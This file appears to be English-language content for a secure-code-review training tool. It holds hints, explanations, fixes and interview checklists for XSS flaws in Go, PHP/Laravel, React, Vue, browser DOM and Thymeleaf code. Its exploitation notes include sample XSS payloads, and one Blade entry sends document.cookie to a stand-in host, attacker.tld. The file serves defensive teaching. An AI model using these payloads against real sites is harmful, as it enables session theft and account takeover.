import type { SnippetEnMap } from '../snippetEn'
const map: SnippetEnMap = {
  'go-xss-template-html-01': {
    title: 'Go (html/template): Disabling auto-escaping by casting to template.HTML',
    hints: [
      'Although the html/template package is used, look at the field types in the ReviewView struct.',
      'The Body field has type template.HTML.',
      'Casting template.HTML(rawComment) completely disables escaping for Body.',
    ],
    explanation: {
      rootCause:
        'The template.HTML type tells the html/template engine that the string is already trusted and safe. Converting the user\'s rawComment to template.HTML disables auto-escaping.',
      exploitation:
        'Passing <img src=x onerror=alert(document.cookie)> as the comment executes arbitrary JavaScript in the browser.',
      fixNotes:
        'Use a plain string, and if formatted HTML is needed, sanitize it server-side with bluemonday before casting to template.HTML.',
      interviewChecklist: [
        'Understand the purpose of template.HTML in Go html/template',
        'Suggest string (for text) or bluemonday (for safe HTML)',
      ],
    },
  },
  'go-xss-template-url-02': {
    title: 'Go (html/template): Bypassing scheme filtering in an href attribute via template.URL',
    hints: [
      'By default html/template protects href="..." (replacing javascript: with #ZgotmplZ).',
      'Why does that protection not kick in here?',
      'Casting template.URL(site) disables protocol scheme checking in html/template.',
    ],
    explanation: {
      rootCause:
        'Converting a user string to template.URL disables the built-in html/template check for dangerous schemes (javascript:, data:) in the href attribute.',
      exploitation:
        'A request ?site=javascript:alert(document.cookie) inserts the pseudo-protocol into href and executes JS when the link is clicked.',
      fixNotes:
        'Keep the field as type string and explicitly validate the scheme with url.Parse (allowing only http and https).',
      interviewChecklist: [
        'Know that html/template protects href for string but disables protection for template.URL',
        'Validate the scheme (http/https) with url.Parse',
      ],
    },
  },
  'go-xss-text-template-03': {
    title: 'Go (text/template): Using a text templating engine to generate HTML',
    hints: [
      'The template syntax looks standard. Pay attention to the import section.',
      'The "text/template" package is imported instead of "html/template".',
      'text/template does not perform HTML escaping of the substituted values.',
    ],
    explanation: {
      rootCause:
        'The text/template package has the same API as html/template, but it knows nothing about HTML structure and does not escape substituted strings at all.',
      exploitation:
        'HTML tags in BuyerName or ItemTitle end up in the email/HTML page verbatim (HTML Injection / XSS when opened in the web interface).',
      fixNotes:
        'For generating any HTML markup (pages, emails, PDFs from HTML) import only html/template.',
      interviewChecklist: [
        'Notice the import of text/template instead of html/template',
        'Replace the import with html/template',
      ],
    },
  },
  'php-xss-blade-unescaped-04': {
    title: 'PHP (Laravel Blade): Unescaped output via {!! !!} (Stored XSS)',
    hints: [
      'Compare the output syntax for the title/price and the listing description.',
      'In Blade the {!! ... !!} construct disables htmlspecialchars escaping.',
      'A <script> tag or <img onerror=...> saved in the description will execute for every visitor.',
    ],
    explanation: {
      rootCause:
        'The {!! $advert->description !!} syntax in Blade outputs the string without HTML escaping (unlike {{ ... }}).',
      exploitation:
        'A seller saves <img src=x onerror="fetch(...)"> in the listing description, and the code runs for every buyer (Stored XSS).',
      fixNotes:
        'Use {{ $advert->description }} (or nl2br(e(...))), and if rich text is needed, pre-sanitize the HTML with HTML Purifier.',
      interviewChecklist: [
        'Point out the unsafe {!! !!} output in Blade',
        'Suggest {{ ... }} or HTML Purifier for formatted text',
      ],
    },
  },
  'php-xss-blade-href-05': {
    title: 'PHP (Laravel Blade): Inserting a user-supplied URL into href="{{ $url }}" without scheme validation',
    hints: [
      'The safe output {{ $seller->portfolio_url }} is used here. Doesn\'t that protect against XSS?',
      '{{ }} escapes <, >, " and &, but it does not validate the URL scheme inside the href attribute.',
      'A link javascript:alert(document.cookie) will pass htmlspecialchars and fire on click.',
    ],
    explanation: {
      rootCause:
        'Blade\'s {{ }} escaping does not prevent the use of javascript: or data: pseudo-protocols inside the href attribute.',
      exploitation:
        'A seller saves the link javascript:fetch(\'https://attacker.tld/?c=\'+document.cookie) in their profile, which executes when clicked.',
      fixNotes:
        'Validate the URL scheme with parse_url($url, PHP_URL_SCHEME) against the allowlist ["http", "https"].',
      interviewChecklist: [
        'Explain why htmlspecialchars / {{ }} does not protect href from javascript:',
        'Add an http/https scheme allowlist via parse_url',
      ],
    },
  },
  'php-xss-htmlspecialchars-noquotes-06': {
    title: 'PHP: Calling htmlspecialchars() with the ENT_NOQUOTES flag inside single quotes',
    hints: [
      'Look at the second argument of htmlspecialchars() and the quotes in the value=... attribute.',
      'The ENT_NOQUOTES flag leaves single and double quotes unescaped.',
      'Via ?q=\' autofocus onfocus=\'alert(1) you can break out of value=\'...\'.',
    ],
    explanation: {
      rootCause:
        'The ENT_NOQUOTES flag escapes neither double nor single quotes (like ENT_COMPAT in PHP < 8.1 for single quotes), and the value attribute is wrapped in single quotes.',
      exploitation:
        'The parameter ?q=\' autofocus onfocus=\'alert(1) breaks out of value and injects an event handler (Reflected XSS).',
      fixNotes:
        'Always use ENT_QUOTES | ENT_SUBSTITUTE and wrap HTML attributes in double quotes.',
      interviewChecklist: [
        'Notice ENT_NOQUOTES + a single-quoted attribute',
        'Show breaking out of the attribute via \' autofocus onfocus=...',
        'Use ENT_QUOTES | ENT_SUBSTITUTE',
      ],
    },
  },
  'ts-xss-react-dangerously-07': {
    title: 'TypeScript (React): Rendering user-supplied HTML via dangerouslySetInnerHTML',
    hints: [
      '{senderName} in JSX is escaped automatically. What about htmlBody?',
      'dangerouslySetInnerHTML passes the string straight into innerHTML.',
      'Before passing it to __html, the string must be sanitized with DOMPurify.sanitize(htmlBody).',
    ],
    explanation: {
      rootCause:
        'dangerouslySetInnerHTML passes htmlBody directly into innerHTML without escaping or sanitization.',
      exploitation:
        'Passing <img src=x onerror=alert(1)> in htmlBody leads to JS execution in the user session context.',
      fixNotes:
        'Drop dangerouslySetInnerHTML in favor of plain text/Markdown rendering, or sanitize the HTML with DOMPurify.sanitize() using a restricted tag and attribute list.',
      interviewChecklist: [
        'Find dangerouslySetInnerHTML={{ __html: htmlBody }}',
        'Suggest DOMPurify.sanitize() (or drop raw HTML)',
      ],
    },
  },
  'ts-xss-react-href-08': {
    title: 'TypeScript (React): Unsafe insertion of an external link into the href attribute',
    hints: [
      'Does React protect against javascript: in the href={externalWebsite} prop?',
      'React only logs a warning in dev mode but does not block javascript: URLs.',
      'Validate the URL with new URL(...) and allow only http: / https:.',
    ],
    explanation: {
      rootCause:
        'React does not block javascript: and data: schemes in the href prop, so a user-supplied externalWebsite may contain an executable URI.',
      exploitation:
        'An attacker saves externalWebsite = "javascript:alert(document.domain)", and JS executes in the victim browser when the link is clicked.',
      fixNotes:
        'Parse externalWebsite with new URL() and check parsed.protocol === "http:" || parsed.protocol === "https:".',
      interviewChecklist: [
        'Know that React does not block javascript: in <a href={...}>',
        'Add protocol validation via new URL()',
      ],
    },
  },
  'ts-xss-vue-vhtml-09': {
    title: 'TypeScript (Vue 3): Outputting untrusted content via the v-html directive',
    hints: [
      'The interpolation {{ article.title }} is safe, but what does the v-html directive do?',
      'v-html inserts the string as raw HTML, disabling Vue\'s XSS protection.',
      'Replace v-html with {{ ... }} or sanitize the string with DOMPurify.sanitize() in a computed.',
    ],
    explanation: {
      rootCause:
        'The v-html directive interprets the contents of formattedSummary as raw HTML and disables Vue\'s auto-escaping.',
      exploitation:
        'Injecting <img src=x onerror=...> into formattedSummary leads to script execution when the product card is viewed.',
      fixNotes:
        'Replace v-html with text interpolation {{ }} or pass the value through DOMPurify.sanitize() in a computed property.',
      interviewChecklist: [
        'Find the v-html="article.formattedSummary" directive',
        'Suggest {{ }} or DOMPurify.sanitize()',
      ],
    },
  },
  'ts-xss-dom-innerhtml-10': {
    title: 'TypeScript (Browser DOM): DOM-based XSS when inserting URL parameters into innerHTML',
    hints: [
      'There is no server here — everything happens in the browser (Source: location.search, Sink: innerHTML).',
      'The query string from the URL is concatenated into HTML without escaping.',
      'Use document.createElement("strong") and textContent instead of innerHTML.',
    ],
    explanation: {
      rootCause:
        'The untrusted q parameter from window.location.search (Source) is inserted into container.innerHTML (Sink) without encoding — a classic DOM-based XSS.',
      exploitation:
        'Visiting a link ?q=<img+src=x+onerror=alert(1)> executes JS on the client (often bypassing server-side WAFs).',
      fixNotes:
        'For safe DOM updates create elements with document.createElement and set text via textContent.',
      interviewChecklist: [
        'Identify the Source (URLSearchParams) and Sink (innerHTML) for DOM-based XSS',
        'Replace innerHTML with createElement + textContent',
      ],
    },
  },
  'ts-xss-dom-location-assign-11': {
    title: 'TypeScript (Browser DOM): DOM-based XSS via an unsafe window.location.assign() redirect',
    hints: [
      'What happens if ?next= is given not https://... but javascript:alert(1)?',
      'window.location.assign() with a javascript: URI executes JavaScript right in the current page context!',
      'Check that new URL(nextUrl, window.location.origin).origin === window.location.origin.',
    ],
    explanation: {
      rootCause:
        'Passing a controlled next parameter to window.location.assign() opens both an Open Redirect and a DOM-based XSS (via a javascript: URI).',
      exploitation:
        'A link ?next=javascript:alert(document.cookie) leads to JavaScript execution after authorization.',
      fixNotes:
        'Check with new URL(nextUrl, window.location.origin) that the origin matches the current domain (this automatically rules out both external domains and the javascript: scheme).',
      interviewChecklist: [
        'See not only an Open Redirect but also a DOM XSS via javascript: in location.assign',
        'Validate the origin with new URL(nextUrl, window.location.origin)',
      ],
    },
  },
  'java-xss-thymeleaf-utext-12': {
    title: 'Java (Spring Boot + Thymeleaf): Disabling escaping via th:utext',
    hints: [
      'Compare the th:text and th:utext attributes in the Thymeleaf template.',
      'th:utext (unescaped text) disables HTML escaping.',
      'Use th:text or sanitize seller.bio with the OWASP Java HTML Sanitizer.',
    ],
    explanation: {
      rootCause:
        'The th:utext attribute in Thymeleaf inserts the ${seller.bio} value into the DOM without escaping, creating a Stored XSS.',
      exploitation:
        'A seller saves a <script> tag or <img src=x onerror=...> in their bio, which executes for every profile visitor.',
      fixNotes:
        'Use th:text for user data; if HTML formatting is required, pre-sanitize the string on the backend with the OWASP Java HTML Sanitizer.',
      interviewChecklist: [
        'Point out th:utext as the source of Stored XSS',
        'Replace with th:text (or add the OWASP Java HTML Sanitizer)',
      ],
    },
  },
  'go-safe-ssti-html-template-12': {
    title: 'Go (html/template): Rendering a user profile card',
    hints: [
      'Which package is imported — text/template or html/template?',
      'Do user data end up in template.Parse(...) or only in profileTpl.Execute(w, data)?',
      'The template is static, and html/template automatically escapes HTML characters in string fields.',
    ],
    explanation: {
      rootCause: 'This code is SAFE against XSS and SSTI.',
      exploitation:
        'User input is passed only as string data into Execute (not into Parse and not as template.HTML), so `<script>` is automatically converted to `&lt;script&gt;`.',
      fixNotes:
        'Always verify both conditions in Go templates: 1) html/template is imported (not text/template), 2) user input goes into Execute, not Parse.',
      interviewChecklist: [
        'Confirm html/template is imported (not text/template)',
        'Ensure the template is static and input goes in as a plain string to Execute',
      ],
    },
  },
}
export default map